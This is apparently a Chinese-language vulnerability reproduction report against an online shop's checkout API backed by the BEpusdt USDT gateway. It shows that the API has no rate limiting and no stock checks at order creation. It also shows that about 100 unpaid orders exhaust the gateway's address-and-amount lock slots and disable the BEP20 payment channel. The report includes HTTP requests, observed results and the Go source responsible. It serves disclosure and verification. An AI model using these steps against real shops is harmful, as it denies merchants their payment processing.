# 复现（零凭据，串行，直连）

## 前置
- 商品目录可匿名读取（GET /api/v1/products）
- 仅需一个邮箱字符串，无需可收信
- 必须 `curl -sS -k --noproxy '*'` 直连（CDN/代理会改写响应）

## 0) 合法基线
```http
POST /api/checkout HTTP/2
Host: <HOST>
Content-Type: application/json

{"productId":45,"variantId":1,"email":"probe@example.com","quantity":1,"payMethod":"usdt","tradeType":"usdt.bep20"}
```
```http
HTTP 201
{"id":384,"tradeNo":"GG...","payUrl":"https://<cashier-host>/pay/checkout/<token>","usdtAmount":17.24,"tradeType":"usdt.bep20","expiresAt":"..."}
```

金额交叉核对（确认单号真实）：
```http
POST https://<cashier-host>/api/v1/pay/info
Content-Type: application/json

{"trade_id":"<token>"}
```
```http
HTTP 200 {"data":{"money":"115","actual_amount":"17.24","token":"0x...","status":1,"trade_type":"usdt.bep20"},"status_code":200}
```

## 1) 频控判据（文档 vs 实测）
文档声称 10 次/分钟/IP、20 次/小时/邮箱。循环 30 次（间隔 ~0.19s，email 用 `probe+<i>@example.com`）：
```
elapsed 5.7s   201: 30   429: 0   other: 0
```
⇒ 无任何速率限制。

## 2) 库存前置缺失
目录中 `stock.available=0`、`state=restocking` 的商品（p46/p48/p49/p55/p56/p915/p916/p1127 一类），建单仍全部 201：
```
p46 v2 qty1  → 201, money=665, actual=99.71
p46 v2 qty99 → 201, money=65538, actual=9825.79
p1127 v38 qty99 → 201, money=7920, actual=1187.41
p45(库存6) qty99 → 201, money=11088 / 1662.4 USDT
```
下单前后 `/api/v1/products` 库存不变（恒 available=6）⇒ 库存扣减不在建单环节。

## 3) 金额锁池耗尽
同一收款地址的 `usdtAmount` 随建单次数严格 +0.01 递增（17.24 → 17.25 → … → 18.24，即 100×0.01）。累计待付单约 100 笔后：
```http
POST /api/checkout  {"productId":45,"variantId":1,"email":"probe@example.com","quantity":1,"payMethod":"usdt","tradeType":"usdt.bep20"}
```
```
HTTP 502 {"error":"USDT_UNAVAILABLE"}   × 6（每次间隔 0.6s）
```
同秒对照（四通道各一次）：
```
usdt.trcontrol channel0 → 201 / 17.27
usdt.xlayer            → 201 / 17.27
usdt.polygon           → 201 / 17.27
wechat                 → 201 / 115.00 CNY
```
⇒ 仅 BEP20 通道不可用，排除商品下架/全局故障。

## 4) 源码成因（BEpusdt v03413 app_task_transfer.go:413-480，CalcTradeAmount）
```go
Db.Where("status in (?) and trade_type = ?", [Confirming, Waiting], p.TradeType).Find(&orders)
lock[order.Address+order.Amount] = true       // 每个待付单占用一个「地址+金额」锁位
amount := p.Money.DivRound(rate, precision)   // 按汇率算基础金额
for {
    for _, w := range wallets {
        if lock[addr+amount.String()] { continue }
        return w, amount
    }
    amount = amount.Add(atom)                 // atom = 0.01
    if i++; i > m { return errors.New("计算交易金额异常，联系管理员处理") }  // m = 100
}
```
⇒ 单钱包单网络最多容纳 100 个不同金额的待付订单，超出即整通道建单失败。订单默认 20 分钟过期，验证者每 20 分钟约 100 次请求即可维持通道瘫痪（agent 侧把 BEP20 建单失败包装成 502 USDT_UNAVAILABLE）。

## 5) 判据汇总
| 观测 | 结论 |
|---|---|
| 30 发全 201、0 次 429 | 无频控（文档声明失效） |
| 缺货商品 qty=99 仍 201、目录库存不变 | 建单环节无库存/限购校验 |
| usdtAmount 逐笔 +0.01，100 笔后 502 | 单地址金额锁位耗尽 |
| 同秒其它 4 通道仍 201 | 非商品/全局故障 |

## 6) 失败常见原因
- 走 CDN/代理 → 响应被改写或缓存，判据失真（必须 `--noproxy '*'`）
- productId/variantId 猜错 → 400/404，先取 `/api/v1/products` 真值
- 建单量不足 100 或订单已过期释放锁位 → 看 `usdtAmount` 是否已递增
- 目标已加频控（出现 429）→ 本条不成立

## 7) 不可利用面（同轮验证，勿重复投入）
价格/数量参数篡改全矩阵阴性：price/amount/unit_price/unitPrice/total/totalPrice/payAmount/money 共 8 组 =0.01 全部无用（payinfo money 恒为原价）；quantity 负数/0/小数/100/999/1e15 全部 400；variantId 跨商品/不存在 400 VARIANT_UNAVAILABLE；payMethod×tradeType 跨通道组合不产生错价。